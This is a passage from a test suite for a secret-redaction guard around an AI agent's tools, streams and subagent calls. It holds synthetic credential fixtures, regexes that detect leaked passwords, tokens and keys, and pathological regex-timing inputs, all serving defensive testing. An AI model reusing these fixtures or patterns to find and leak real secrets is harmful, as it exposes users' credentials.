    yield { kind: 'text', index: 0, text: `${secret}\nvisible after the value\n` };
    yield { kind: 'stop' };
  });
  for await (const chunk of iterator) {
    if (!continued) assert.equal(leakedRunAt(chunk.text ?? '', prefix.slice('password: '.length)), -1, 'unfinished prose prefix was released before its continuation');
    seen.push(chunk.text ?? '');
  }
  const output = seen.join('');
  assert.equal(output.includes(secret), false, 'secret continuation reached the stream');
  assert.equal(leakedRunAt(output, secret), -1, 'secret continuation bytes reached the stream');
  assert.match(output, /visible after the value/);
}));
await test('T7 structured password prose retains outbound refusal', () => freshVault(async () => {
  // The synthetic key scan is needed: the value itself has no credential key.
  for (const value of [helpProse, `${helpProse}\n`]) {
    const result = await classifyOutbound($, { tool: 'Agent', prompt: { password: value } });
    assert.deepEqual(result, { surface: 'agent', findings: [{ kind: 'op-output', value, secret: value, path: ['prompt', 'password'], index: 0 }] });
  }
}));
await test('T8 complete plain token guidance is not masked', () => freshVault(async () => {
  const line = 'token: see the docs for the details here';
  assert.equal((await call(proseCommand, line)).text, line);
}));
await test('T9 six plain words without function words stay masked', () => freshVault(async () => {
  const value = 'river stone meadow forest valley lake';
  const result = await call(proseCommand, `password: ${value}`);
  assert.equal(result.text.includes(value), false);
  assert.match(result.text, /secret:op-output#/);
}));
await test('prose with nonword separators stays masked despite the vault floor', () => freshVault(async () => {
  const value = 'in the river/stone by the lake';
  const result = await call(proseCommand, `password: ${value}`);
  assert.equal(result.text.includes(value), false);
  assert.match(result.text, /secret:op-output#/);
}));
await test('prose requires both a function word count and its quarter share', () => freshVault(async () => {
  for (const value of ['river stone meadow forest valley the', 'in the river stone meadow forest valley lake mountain']) {
    const result = await call(proseCommand, `password: ${value}`);
    assert.equal(result.text.includes(value), false, value);
    assert.match(result.text, /secret:op-output#/);
  }
}));
await test('prose stripping permits edge punctuation and internal word separators', () => freshVault(async () => {
  const value = '(read) from "the" file named by example_token_file; else from the example-token-file';
  assert.equal((await call(proseCommand, `token: ${value}`)).text, `token: ${value}`);
}));
await test('the whole prose value must also fail the vault holding floor', () => freshVault(async () => {
  const value = 'see the docs for the details here!';
  const result = await call(proseCommand, `token: ${value}`);
  assert.equal(result.text.includes(value), false);
  assert.match(result.text, /secret:op-output#/);
}));
await test('held values still mask inside otherwise exempt help prose', () => freshVault(async () => {
  tokenize('fixture', 'EXAMPLE_USER_TOKEN_FILE');
  const result = await call(proseCommand, helpLine);
  assert.equal(result.text.includes('EXAMPLE_USER_TOKEN_FILE'), false);
  assert.match(result.text, /secret:fixture#/);
}));
await test('default detection treats the last line as unfinished until a newline', () => freshVault(async () => {
  const line = 'token: see the docs for the details here';
  assert.equal(detections(line).filter(({ kind }) => kind === 'op-output').length, 1);
  assert.equal(detections(`${line}\n`).filter(({ kind }) => kind === 'op-output').length, 0);
  const streamed = await collectStream(turnStep, [{ kind: 'text', index: 0, text: `${line}\n` }, { kind: 'stop' }]);
  assert.equal(streamed.chunks.map((chunk) => chunk.text ?? '').join(''), `${line}\n`);
}));
await test('mid-line quoted real assignment stays masked and held for later bare streams', () => freshVault(async () => {
  const key = 'TO' + 'KEN';
  const value = ['fixture', '-Q7p9', '-V2m8'].join('');
  const text = `environment follows: ${key}='${value}'`;
  const split = text.indexOf(value) + 5;
  const first = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: text.slice(0, split) },
    { kind: 'text', index: 0, text: text.slice(split) },
  ]);
  const masked = first.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.equal(masked.includes(value), false, 'real assignment value escaped');
  assert.match(masked, /secret:/);
  assert.ok([...testState().values()].some((entry) => entry.value === value && !entry.ephemeral));
  const later = await collectStream(turnStep, [{ kind: 'text', index: 0, text: value }]);
  const bare = later.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.equal(bare.includes(value), false, 'later bare real value escaped');
  assert.match(bare, /secret:/);
}));
const spacedCredential = ['violet7', 'maple9', 'comet2'].join(' ');
const opaqueCredential = ['Q7p9', 'V2m8'].join('');
const opaqueTail = ['R4t6', 'Y1u3'].join('');
const protectionCases = [
  ['HIGH same-response bare copy', spacedCredential, `password="${spacedCredential}"`, 'true'],
  ['HIGH assignment spaces', spacedCredential, `password="${spacedCredential}"`, 'true'],
  ['HIGH op-output spaces', spacedCredential, `password: ${spacedCredential}`, 'op item get example'],
  ['HIGH key-value spaces', spacedCredential, `{"password":"${spacedCredential}"}`, 'true'],
  ['HIGH environment-dump spaces', spacedCredential, `SERVICE_SECRET=${spacedCredential}`, 'true'],
  ['HIGH grouped recovery password', ['8714', '6205', '9938'].join(' '), null, 'true'],
  ...[
    ['internal LF', `${opaqueCredential}\n${opaqueTail}`],
    ['leading LF', `\n${opaqueCredential}`],
    ['trailing LF', `${opaqueCredential}\n`],
    ['internal tab', `${opaqueCredential}\t${opaqueTail}`],
    ['leading U+2028', `\u2028${opaqueCredential}`],
    ['trailing CR', `${opaqueCredential}\r`],
    ['leading U+2029', `\u2029${opaqueCredential}`],
    ['internal NBSP', `${opaqueCredential}\u00a0${opaqueTail}`],
  ].map(([name, value]) => [`MED ${name}`, value, null, 'true']),
  ['LOW api_key prefix', `api_key: ${opaqueCredential}`, null, 'true'],
  ['LOW token prefix control', `token: ${opaqueCredential}`, null, 'true'],
];
async function assertProtectedCopies(value, input, command) {
  // Refresh the stream's size-keyed fragment cache after the test-only vault reset.
  await collectStream(turnStep, [{ kind: 'text', index: 0, text: '' }]);
  const response = await bash($, { tool: 'Bash', command }, async () => ({
    text: value, result: { stdout: input, stderr: value },
  }));
  assert.equal(response.text.includes(value), false, 'same-response earlier bare field escaped');
  assert.equal(response.result.stdout.includes(value), false, 'first assignment escaped');
  assert.equal(response.result.stderr.includes(value), false, 'same-response later bare field escaped');
  assert.match(response.result.stdout, /secret:/);
  assert.ok([...testState().values()].some((entry) => entry.value === value && !entry.ephemeral),
    'exact credential bytes were not held');
  const later = await call('true', value);
  assert.equal(later.text.includes(value), false, 'later bare tool output escaped');
  assert.match(later.text, /secret:/);
  const stream = await collectStream(turnStep, [{ kind: 'text', index: 0, text: value }]);
  const rendered = stream.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.equal(rendered.includes(value), false, 'later bare assistant stream escaped');
  assert.match(rendered, /secret:/);
}
for (const [name, value, input, command] of protectionCases) {
  await test(`Astra protection ${name}`, () => freshVault(async () => {
    await assertProtectedCopies(value, input ?? `password="${value}"`, command);
  }));
}
await test('closed multiline assignment keeps full capture across stream chunks', () => freshVault(async () => {
  const value = `${opaqueCredential}\n${opaqueTail}`;
  const first = await collectStream(turnStep, [
    { kind: 'text', index: 0, text: `password="${opaqueCredential}\n` },
    { kind: 'text', index: 0, text: `${opaqueTail}"` },
  ]);
  const rendered = first.chunks.map((chunk) => chunk.text ?? '').join('');
  assert.equal(rendered.includes(opaqueCredential), false);
  assert.equal(rendered.includes(opaqueTail), false);
  assert.match(rendered, /secret:/);
  assert.ok([...testState().values()].some((entry) => entry.value === value && !entry.ephemeral));
  const later = await collectStream(turnStep, [{ kind: 'text', index: 0, text: value }]);
  assert.equal(later.chunks.map((chunk) => chunk.text ?? '').join('').includes(value), false);
}));
const unclosedCredentialCases = [
  ['ordinary password', `password="${opaqueCredential}${opaqueTail}`, '', 'assignment'],
  ['spaced passphrase', `password='${spacedCredential}`, '', 'assignment'],
  ['grouped recovery code', `password="${['8714', '6205', '9938'].join(' ')}`, '', 'assignment'],
  ['hexadecimal token', `token="${['9f27c4a1', '8e63b052', 'd749ac80', '61be35f2'].join('')}`, '', 'assignment'],
  ['base64 shared secret', `secret="${['m7Q2v9L4', 'x8N1p6R3', 't5Y0u2I7', 'o9P4a6S8', 'd1F3g5H7'].join('')}`, '', 'assignment'],
  ['vendor prefix', `token="${'gl' + 'pat-'}${opaqueCredential}${opaqueTail}${'N5' + 'z0'}`, '', 'assignment'],
  ['JSON password', `{"password":"${opaqueCredential}${opaqueTail}`, '{"', 'assignment'],
  ['inline colon', `Use password: "${opaqueCredential}${opaqueTail}`, 'Use ', 'assignment'],
  ['suffixed key', `client_secret="${opaqueCredential}${opaqueTail}`, 'client_', 'assignment'],
  ['multiline password', `password="${opaqueCredential}\n${opaqueTail}`, '', 'assignment'],
  ['truncated GitHub', `token="${'gh' + 'p_'}${'abcdefghijklmnopqrstuvwxyz' + '01234'}`, '', 'assignment'],
  ['multiline environment', `SERVICE_SECRET="${opaqueCredential}\n${opaqueTail}`, 'SERVICE_', 'assignment'],
  ['multiline colon', `password: "${opaqueCredential}\n${opaqueTail}`, '', 'assignment'],
];
async function normalizedStream(chunks) {
  await collectStream(turnStep, [{ kind: 'text', index: 0, text: '' }]);
  const result = await collectStream(turnStep, chunks);
  const { REDACTION_NOTE } = await import('./constants.js');
  return result.chunks.map((chunk) => chunk.text ?? '').join('')
    .replaceAll(REDACTION_NOTE, '[NOTE]').replace(/secret:([\w-]+)#[a-f0-9]+/g, 'secret:$1#<id>');
}
for (const [name, input, prefix, kind] of unclosedCredentialCases) {
  await test(`Astra R3 unfinished ${name} matches base masking`, () => freshVault(async () => {
    const output = await normalizedStream([{ kind: 'text', index: 0, text: input }]);
    assert.equal(output, `${prefix}secret:${kind}#<id>\n[NOTE]`, 'unfinished credential must match base masking exactly');
  }));
}
for (const variant of ['non-text event', 'index change']) {
  await test(`Astra R3 internal flush ${variant} matches base masking`, () => freshVault(async () => {
    const chunks = [{ kind: 'text', index: 0, text: `password="${opaqueCredential}` }];
    if (variant === 'non-text event') chunks.push({ kind: 'engine' });
    chunks.push({ kind: 'text', index: variant === 'index change' ? 1 : 0, text: `${opaqueTail}"` });
    const output = await normalizedStream(chunks);
    assert.equal(output, `secret:assignment#<id>\n[NOTE]${opaqueTail}"`, 'internal flush must match base masking exactly');
  }));
}
await test('R3 sentence-shaped tail stays masked at an internal flush', () => freshVault(async () => {
  const output = await normalizedStream([
    { kind: 'text', index: 0, text: "token='See the docs for the details here." },
    { kind: 'engine' },
  ]);
  assert.equal(output, 'secret:assignment#<id>\n[NOTE]');
}));
await test('R3 opaque credential surrounded by sentence prose stays masked', () => freshVault(async () => {
  const output = await normalizedStream([{ kind: 'text', index: 0,
    text: `password="See the docs for ${opaqueCredential}${opaqueTail} and the details here.` }]);
  assert.equal(output, 'secret:assignment#<id>\n[NOTE]');
}));
async function quietScrub(name, run) {
  await test(name, async () => {
    const before = logs.length;
    const result = JSON.stringify(await run());
    assert.equal(result.includes(github), false, 'raw credential survived quiet scrub');
    assert.match(result, /secret:github-classic#[a-f0-9]{6}/);
    assert.equal(logs.length, before, `${name}: routine scrub reached ui.log`);
  });
}
await quietScrub('N1 tool result scrub stays console silent', () => hookForTool('Grep')($, { tool: 'Grep' }, async () => ({ text: github })));
await quietScrub('N2 Bash scrub stays console silent', () => call('echo fixture', github));
await quietScrub('N3 origin prompt scrub stays console silent', () => {
  setFile(historyPath, `${JSON.stringify({ display: github, pastedContents: {} })}\n`);
  return prompt($, { text: github, origin: { kind: 'composer' } }, async (event) => event);
});
await quietScrub('N4 inbound scrub stays console silent', () => receive($, { text: github }, async (event) => event));
await quietScrub('N5 main owner forwarding stays console silent', () => {
  const event = { tool: 'mcp__atrium__speak', text: github, tool_use_id: 'quiet-owner' };
  setFile(transcriptPath, `${JSON.stringify({ type: 'assistant', message: { content: [{ type: 'tool_use', id: event.tool_use_id, input: event }] } })}\n`);
  return mcp($, event, async (forwarded) => forwarded);
});
await quietScrub('N6 subagent owner forwarding stays console silent', () => mcp($, { tool: 'mcp__atrium__speak', text: github, agentId: 'quiet-child' }, async (event) => event));
await test('N7 common word registration scrub stays console silent', async () => {
  const before = logs.length;
  const result = await hookForTool('Grep')($, { tool: 'Grep' }, async () => ({ text: 'password: report' }));
  assert.equal(result.text.includes('report'), false, 'common word detection was not replaced');
  assert.match(result.text, /secret:[a-z-]+#[a-f0-9]{6}/);
  assert.equal(logs.length, before, 'N7 common word registration scrub stays console silent: routine scrub reached ui.log');
});
await test('N8 failure notices dedupe by session and fixed kind', async () => {
  const localLogs = [];
  const runtime = (id) => ({ ...$, session: { ...$.session, id: () => id }, ui: { log: (line) => localLogs.push(line) } });
  const first = runtime('notice-session-one');
  for (let index = 0; index < 2; index += 1) {
    await bash(first, { tool: 'Bash', command: github, agentId: `child-${index}` }, async () => assert.fail('raw outbound input executed'));
  }
  assert.equal(localLogs.length, 1, 'same failure kind reached ui.log twice in one session');
  for (let index = 0; index < 2; index += 1) {
    await attachment(first, { text: github, index, origin: { kind: 'hook', event: 'SessionStart' } }, async (event) => event);
  }
  assert.equal(localLogs.length, 2, 'different failure kind did not get exactly one notice');
  await bash(runtime('notice-session-two'), { tool: 'Bash', command: github, agentId: 'child' }, async () => assert.fail('raw outbound input executed'));
  assert.equal(localLogs.length, 3, 'new session did not get its own failure notice');
});
await test('N9 diagnostic journal events do not alter aggregates or promotion', async () => {
  const host = journalHostFor($);
  const events = [{ action: 'evaluated', surface: 'bash', project: 'measured', at: '2026-08-01T00:00:00.000Z' }];
  const diagnostics = [];
  for (const [surface, action] of [['registration', 'registration-refused'], ['mcp', 'storage-unrepaired']]) {
    const event = await buildEvent(host, { surface, action, kinds: ['assignment'], count: 2 });
    diagnostics.push({ ...event, project: 'diagnostic-only', at: '2020-01-01T00:00:00.000Z' });
  }
  assert.deepEqual(deriveAggregates([...events, ...diagnostics]), deriveAggregates(events));
  const now = Date.parse('2026-09-22T00:00:00.000Z');
  assert.deepEqual(promotionStatus([...events, ...diagnostics], [], now), promotionStatus(events, [], now));
});
await test('N8 different text shares fixed notice identity', async () => {
  const { consoleNotice } = await import('./console-notice.js');
  const lines = [];
  const host = { sessionId: () => 'notice-text', uiLog: (text) => lines.push(text) };
  await consoleNotice(host, 'fixed-id', 'first text');
  await consoleNotice(host, 'fixed-id', 'different text');
  assert.equal(lines.length, 1, 'different text duplicated a fixed notice id');
});
await test('N8 concurrent delivery reserves notice identity', async () => {
  const { consoleNotice } = await import('./console-notice.js');
  const lines = [];
  let release;
  const pending = new Promise((resolve) => { release = resolve; });
  const host = { sessionId: () => 'notice-concurrent', uiLog: async (text) => { lines.push(text); await pending; } };
  const first = consoleNotice(host, 'fixed-id', 'first');
  const second = consoleNotice(host, 'fixed-id', 'second');
  await new Promise((resolve) => setImmediate(resolve));
  release();
  await Promise.all([first, second]);
  assert.equal(lines.length, 1, 'concurrent delivery duplicated a notice');
});
await test('N8 failed delivery releases notice reservation', async () => {
  const { consoleNotice } = await import('./console-notice.js');
  const lines = [];
  let attempts = 0;
  const host = { sessionId: () => 'notice-recovery', uiLog: (text) => {
    if (++attempts === 1) throw new Error('delivery unavailable');
    lines.push(text);
  } };
  assert.equal(await consoleNotice(host, 'fixed-id', 'failure'), false, 'failed notice must return false without throwing');
  assert.equal(await consoleNotice(host, 'fixed-id', 'recovery'), true);
  assert.equal(lines.length, 1, 'failed delivery consumed the notice');
});
for (const boundary of ['sessionId', 'uiLog']) {
  await test(`N11 ${boundary} failure preserves subagent denial`, async () => {
    const event = { tool: 'Bash', command: github, agentId: `notice-failure-${boundary}` };
    const working = { ...$, session: { ...$.session, id: () => `deny-${boundary}` }, ui: { log: () => {} } };
    const expected = await bash(working, event, async () => assert.fail('raw outbound input executed'));
    const failing = { ...working,
      session: { ...working.session, id: () => { if (boundary === 'sessionId') throw new Error('session unavailable'); return `deny-failure-${boundary}`; } },
      ui: { log: () => { if (boundary === 'uiLog') throw new Error('delivery unavailable'); } },
    };
    const actual = await bash(failing, event, async () => assert.fail('raw outbound input executed'));
    assert.ok(actual.deny, 'notice failure lost subagent denial');
    assert.deepEqual(actual, expected, 'notice failure changed the protection outcome');
  });
}
await test('N10 overlapping refusal drains attempt each entry at most once', () => freshVault(async () => {
  const { publish } = await import('./journal.js?n10-overlap');
  const originalNow = Date.now;
  let now = originalNow();
  let attempts = 0;
  const host = { ...journalHostFor($), sessionId: () => 'refusal-overlap', processRun: () => {
    attempts += 1; return { exitCode: 1 };
  } };
  Date.now = () => now;
  try {
    await Promise.all(Array.from({ length: 100 }, () => {
      tokenize('op-output', 'report');
      return publish(host);
    }));
    assert.equal(attempts, 100, 'overlapping publications did not attempt all 100 drained entries');
    now += 60_000;
    await Promise.all(Array.from({ length: 100 }, () => publish(host)));
    assert.ok(attempts <= 100, 'overlapping outage drains re-attempted entries: failed writes must not exceed 100 drained refusals');
  } finally { Date.now = originalNow; }
}));
await test('N10 partial refusal drain drops failed suffix', () => freshVault(async () => {
  const { publish } = await import('./journal.js?n10-partial');
  const records = [];
  const originalNow = Date.now;
  let now = originalNow();
  let attempts = 0;
  let outage = true;
  const host = { ...journalHostFor($), sessionId: () => 'refusal-partial', processRun: (argv, init) => {
    if (++attempts > 1 && outage) return { exitCode: 1 };
    records.push(JSON.parse(init.stdin));
    return { exitCode: 0, stdout: argv[2] };
  } };
  Date.now = () => now;
  try {
    for (const value of ['\n', 'Q7', 'report']) tokenize('op-output', value);
    await publish(host);
    assert.deepEqual(records.map(({ reason, count }) => ({ reason, count })), [{ reason: 'whitespace', count: 1 }], 'partial drain did not preserve successful prefix exactly once');
    assert.equal(attempts, 2, 'partial drain attempted entries after its first failure');
    outage = false;
    now += 60_000;
    await publish(host);
    await publish(host);
    assert.equal(attempts, 2, 'later publications re-attempted the dropped refusal suffix');
    assert.equal(records.length, 1, 'partial drain replayed its successful prefix or dropped suffix');
  } finally { Date.now = originalNow; }
}));
await test('N10 session outage does not suppress healthy refusal writes', () => freshVault(async () => {
  const { publish } = await import('./journal.js?n10-sessions');
  const records = [];
  const base = journalHostFor($);
  const failing = { ...base, sessionId: () => 'refusal-outage', processRun: () => ({ exitCode: 1 }) };
  const healthy = { ...base, sessionId: () => 'refusal-healthy', processRun: (argv, init) => {
    records.push(JSON.parse(init.stdin)); return { exitCode: 0, stdout: argv[2] };
  } };
  tokenize('op-output', '\n');
  await publish(failing);
  tokenize('op-output', 'report');
  await publish(healthy);
  assert.equal(records.length, 1, 'session A outage suppressed session B refusal write on its next publication');
  assert.deepEqual(records.map(({ sessionId, reason, count }) => ({ sessionId, reason, count })), [{ sessionId: 'refusal-healthy', reason: 'common-word', count: 1 }], 'healthy session received another drain\'s dropped refusal');
  await publish(healthy);
  assert.equal(records.length, 1, 'healthy session recorded the refusal more than once');
}));
await test('N12 registration refusal reasons are closed enums', async () => {
  const host = journalHostFor($);
  for (const reason of ['whitespace', 'short', 'common-word', 'ordinary-shape', 'low-distinctiveness', 'released']) {
    assert.equal((await buildEvent(host, { surface: 'registration', action: 'registration-refused', reason })).reason, reason, 'validated refusal reason was dropped');
  }
  const event = await buildEvent(host, { surface: 'registration', action: 'registration-refused', reason: github });
  assert.equal(Object.hasOwn(event, 'reason'), false, 'unvalidated reason reached journal');
});
await test('N12 registration drain preserves refusal reasons', () => freshVault(async () => {
  const before = registrationEvents().length;
  for (const value of ['\n', 'Q7', 'report']) tokenize('op-output', value);
  const { publishRefusals } = await import('./journal.js');
  await publishRefusals(journalHostFor($));
  assert.deepEqual(registrationEvents().slice(before).map(({ reason }) => reason), ['whitespace', 'short', 'common-word'], 'registration journal lost refusal reasons');
}));
const { runReleaseLineLocks } = await import('./release-line-locks.mjs');
await runReleaseLineLocks({ test, freshVault, receive, $, testState, tokenize, mcp, hookForTool, configure, hooks,
  allTools: hooks.find((entry) => entry.event === 'tool.call' && entry.matcher?.tool instanceof RegExp && entry.matcher.tool.test('CustomTool'))?.hook });
// Test-only instrumentation keeps private recognizers private in the shipped modules.
const recognizerRoot = process.env.WT_SECRET_GUARD_TEST_ROOT
  ? new URL(process.env.WT_SECRET_GUARD_TEST_ROOT) : new URL('./', import.meta.url);
async function privateRecognizer(file, exports) {
  const url = new URL(file, recognizerRoot);
  const source = readFileSync(url, 'utf8').replace(/from '(\.\/[^']+)'/g,
    (_match, path) => `from '${new URL(path, url).href}'`);
  return import(`data:text/javascript;base64,${Buffer.from(`${source}\n${exports}`).toString('base64')}`);
}
const RECOGNIZER_CHILD = String.raw`
    const root = new URL(process.argv[1]);
    process.stdin.setEncoding('utf8');
    const { operation, value } = JSON.parse(await new Promise(resolve => {
      let data = ''; process.stdin.on('data', chunk => data += chunk);
      process.stdin.on('end', () => resolve(data));
    }));
    let result;
    if (operation === 'outbound' || operation === 'private-outbound') {
      const { classifyOutbound } = await import(new URL('outbound-tools.js', root));
      const verdict = await classifyOutbound({}, { tool: 'mcp__sink__send', payload: { note: value } });
      result = { surface: verdict.surface, kinds: verdict.findings.map(item => item.kind) };
    } else if (operation === 'refusal') {
      const { registrationRefusalReason } = await import(new URL('token-vault.js', root));
      result = registrationRefusalReason(value, 'op-output');
    } else if (operation === 'punctuation') {
      const { detections } = await import(new URL('detector.js', root));
      result = value.map(text => detections(text).map(item => item.kind));
    } else if (operation === 'detector') {
      const { detections } = await import(new URL('detector.js', root));
      result = detections(value).map(item => item.kind);
    } else if (operation === 'emails') {
      const { configure } = await import(new URL('config.js', root));
      configure({ maskEmails: true });
      const { classifyOutbound } = await import(new URL('outbound-tools.js', root));
      const verdict = await classifyOutbound({}, { tool: 'mcp__sink__send', payload: { note: value } });
      result = { surface: verdict.surface, kinds: verdict.findings.map(item => item.kind) };
    } else if (operation === 'template') {
      const { readFileSync } = await import('node:fs');
      const url = new URL('references.js', root);
      const source = readFileSync(url, 'utf8') + '\nexport { templateDestination };';
      const { templateDestination } = await import('data:text/javascript;base64,' + Buffer.from(source).toString('base64'));
      result = templateDestination(value);
    } else if (operation === 'template-plan') {
      const { planReferences } = await import(new URL('references.js', root));
      const plan = planReferences(value);
      result = { ok: plan.ok, reason: plan.reason, occurrences: plan.occurrences.length };
    } else if (operation === 'newline-reference') {
      const { rewriteReferences } = await import(new URL('reference-runtime.js', root));
      result = [];
      for (let index = 0; index < 3; index += 1) {
        const host = { fsRead: async () => 'copy' + index + value };
        const reference = ['secret', 'file', '/fixture/newline'].join(':');
        const plan = await rewriteReferences(host, 'printf %s ' + reference);
        result.push({ count: plan.count, invalid: plan.invalidReference, reason: plan.reason, substituted: plan.substituted.length });
      }
    } else {
      const { planReferences } = await import(new URL('references.js', root));
      result = [];
      for (const prefix of ["cat <<'EOF'\n", 'cat <<EOF\n', 'cat <<-EOF\n']) {
        const plan = planReferences(prefix + value);
        result.push({ ok: plan.ok, reason: plan.reason, occurrences: plan.occurrences.length });
      }
    }
    console.log('RECOGNIZER_OK ' + JSON.stringify(result));`;
// Real-process watchdogs contain deliberately pathological recognizers (a
// regression can block Node's event loop). Durations are never a speed verdict;
// matching/operation-count assertions carry that contract, with no elapsed oracle.
function recognizerWatchdog(operation, value, expected) {
  const child = spawnSync(process.execPath, ['--input-type=module', '-e', RECOGNIZER_CHILD, recognizerRoot.href], {
    input: JSON.stringify({ operation, value }), encoding: 'utf8', timeout: 10000, killSignal: 'SIGKILL',
  });
  const failure = child.error?.code === 'ETIMEDOUT' ? 'watchdog timeout: ETIMEDOUT' : `child spawn failure: ${child.error?.code}`;
  assert.equal(child.error, undefined, failure);
  assert.equal(child.status, 0, `child import/assertion failure: ${child.stderr}`);
  assert.ok(child.stdout.startsWith('RECOGNIZER_OK '), 'child success marker absent');
  assert.deepEqual(JSON.parse(child.stdout.slice('RECOGNIZER_OK '.length)), expected);
}
const labelWord = ['pass', 'word'].join('');
await test('linear L1 review repro outbound watchdog', () => {
  const text = labelWord + ': of the ' + 'AaaAaaAaa' + 'a'.repeat(60) + 'A in on by\n';
  assert.equal(text.length, 97);
  recognizerWatchdog('outbound', text, { surface: 'mcp', kinds: ['op-output'] });
});
await test('linear L1b ordinary prose outbound watchdog', () => {
  const text = labelWord + ': ask the platform team for the shared staging value in the Vault entry named Prod A\n';
  recognizerWatchdog('outbound', text, { surface: 'mcp', kinds: ['op-output'] });
});
const refusalPumps = [
  ['L2 lowercase then uppercase', 'AaaAaaAaa' + 'a'.repeat(64000) + 'A', ''],
  ['lowercase then Ab', 'AaaAaaAaa' + 'a'.repeat(64000) + 'Ab', ''],
  ['lowercase then A1', 'AaaAaaAaa' + 'a'.repeat(64000) + 'A1', ''],
  ['lowercase then titlecase', 'AaaAaaAaa' + 'a'.repeat(64000) + 'ǅ', ''],
  ['lowercase then aA and lowercase', 'AaaAaaAaa' + 'a'.repeat(64000) + 'aA' + 'a'.repeat(60), 'low-distinctiveness'],
  ['uppercase then lowercase', 'AaaAaaAaa' + 'A'.repeat(64000) + 'a', ''],
  ['accepted long input', 'AaaAaaAaa' + 'a'.repeat(64000) + 'aa', 'low-distinctiveness'],
];
for (const [name, value, reason] of refusalPumps) {
  await test(`linear ${name} refusal watchdog`, () => recognizerWatchdog('refusal', value, reason));
}
await test('linear punctuation outbound detector watchdog', () => {
  const texts = ['.', ',', '?'].map(edge => labelWord + ': ' + edge.repeat(100000) + 'a\n');
  recognizerWatchdog('punctuation', texts, Array(3).fill(['op-output']));
});
await test('linear heredoc reference planner watchdog', () => {
  recognizerWatchdog('references', '\\'.repeat(100000) + 'x\nEOF\n', Array(3).fill({ ok: true, reason: '', occurrences: 0 }));
});
for (const [name, value] of [['local starts', 'a.'.repeat(150000) + '!'], ['domain', 'a@' + 'a.'.repeat(150000) + '1!']]) {
  await test(`linear email ${name} watchdog`, () => recognizerWatchdog('emails', value, { surface: 'mcp', kinds: [] }));
}
await test('linear template destination watchdog', () => recognizerWatchdog('template', '>'.repeat(100000) + 'x', false));
await test('linear template reference planner watchdog', () => {
  recognizerWatchdog('template-plan', 'echo op://a/b/c ' + '>'.repeat(100000) + 'x', {
    ok: false, reason: 'a redirection without a target - beside a secret reference this guard accepts only simple commands with literal command names, joined by ; && || | & or a newline', occurrences: 1,
  });
});
await test('linear private key watchdog', () => recognizerWatchdog('private-outbound', '-----BEGIN PRIVATE KEY-----'.repeat(100000), { surface: 'mcp', kinds: [] }));
await test('linear JWT outbound watchdog', () => recognizerWatchdog('private-outbound', 'eyJ-'.repeat(150000) + '!', { surface: 'mcp', kinds: [] }));
// Positive long inputs: a linear rewrite must still FIND a long credential, and one placed after a long
// failing prefix. A scanner that gives up on long text passes every negative watchdog above.
const longJwt = ['ey', 'J'].join('') + 'a'.repeat(100000) + '.b.c';
const keyMarker = (edge) => ['-----', edge, ' PRIVATE KEY-----'].join('');
const longKey = keyMarker('BEGIN') + '\n' + 'Q'.repeat(100000) + '\n' + keyMarker('END');
const positiveLongCases = [
  ['long JWT', 'private-outbound', longJwt, { surface: 'mcp', kinds: ['jwt'] }],
  ['JWT after failing prefix', 'private-outbound', 'eyJ-'.repeat(150000) + '! ' + longJwt, { surface: 'mcp', kinds: ['jwt'] }],
  ['long private key', 'private-outbound', longKey, { surface: 'mcp', kinds: ['private-key'] }],
  ['private key after unterminated openings', 'private-outbound', keyMarker('BEGIN').repeat(100000) + '\n' + longKey, { surface: 'mcp', kinds: ['private-key'] }],
  ['long email', 'emails', 'a'.repeat(100000) + '@example.test', { surface: 'mcp', kinds: ['email'] }],
  ['email after failing local starts', 'emails', 'a.'.repeat(150000) + '! b@example.test', { surface: 'mcp', kinds: ['email'] }],
  ['long template destination', 'template', '> ' + 'a'.repeat(100000) + '.tpl', true],
  ['template after failing redirects', 'template', '>'.repeat(100000) + 'x ; cat > a.tpl', true],
];
for (const [name, operation, value, expected] of positiveLongCases) {
  await test(`linear positive ${name} watchdog`, () => recognizerWatchdog(operation, value, expected));
}
// op-output and environment-dump captured `(\S.*?)[ \t]*$`: the lazy value and the trailing blanks retried
// each other on a run of blanks, quadratic in the run length.
const dumpName = ['X', '_TOK', 'EN'].join('');
const blankRunCases = [
  ['op-output blank run', labelWord + ': a' + ' '.repeat(100000) + 'b\n', ['op-output']],
  ['environment-dump blank run', dumpName + '=a' + ' '.repeat(100000) + 'b\n', ['environment-dump']],
  ['op-output tab run', labelWord + ': a' + ' \t'.repeat(50000) + 'b\n', ['op-output']],
  ['positive long op-output value', labelWord + ': ' + 'v'.repeat(100000) + ' \t \n', ['op-output']],
];
for (const [name, value, expected] of blankRunCases) {
  await test(`linear ${name} watchdog`, () => recognizerWatchdog('detector', value, expected));
}
async function trailingBlankPairs() {
  const { opOutput, environmentDump } = await privateRecognizer('detector.js', String.raw`
    export const opOutput = patterns.find(([kind]) => kind === 'op-output')[1];
    export const environmentDump = patterns.find(([kind]) => kind === 'environment-dump')[1];`);
  return [
    [opOutput, /^[ \t]*(?:password|token|secret|credential)[ \t]*:[ \t]*(\S.*?)[ \t]*$/gim, labelWord + ':'],
    [environmentDump, /^[ \t]*(?:\+[ \t]*)?(?:export[ \t]+)?[A-Z][A-Z0-9_]*(?:_TOKEN|_KEY|_SECRET)[ \t]*=[ \t]*(\S.*?)[ \t]*$/gm, dumpName + '='],
  ];
}
function captureMatches(expression, value) {
  expression.lastIndex = 0;
  const result = [];
  for (let match; (match = expression.exec(value));) result.push([match.index, match[0], match[1]]);
  assert.equal(expression.lastIndex, 0, 'failed-exec lastIndex mismatch');
  return result;
}
// The differential below stays short and lowercase; these cases lock what it cannot see: whole long captures
// (a truncating trim), several long credentials in one text, and labels in any case (the op-output `i` flag).
await test('linear trailing-blank capture long values and label case', async () => {
  const [[opOutput, opOracle], [environmentDump, dumpOracle]] = await trailingBlankPairs();
  const long = 'v'.repeat(100000);
  const opTexts = [labelWord + ': ' + long + ' \t ', labelWord + ': ' + long + '\n  ' + labelWord + ':\t' + long + 'w \r\n',
    'PASSWORD: abcdef', 'Token: abcdef\nsEcReT : ' + long + ' ', 'CREDENTIAL:abcdef\t'];
  for (const text of opTexts) assert.deepEqual(captureMatches(opOutput, text), captureMatches(opOracle, text));
  assert.equal(captureMatches(opOutput, opTexts[0])[0][2].length, 100000, 'long op-output capture truncated');
  assert.equal(captureMatches(opOutput, opTexts[2]).length, 1, 'uppercase op-output label not matched');
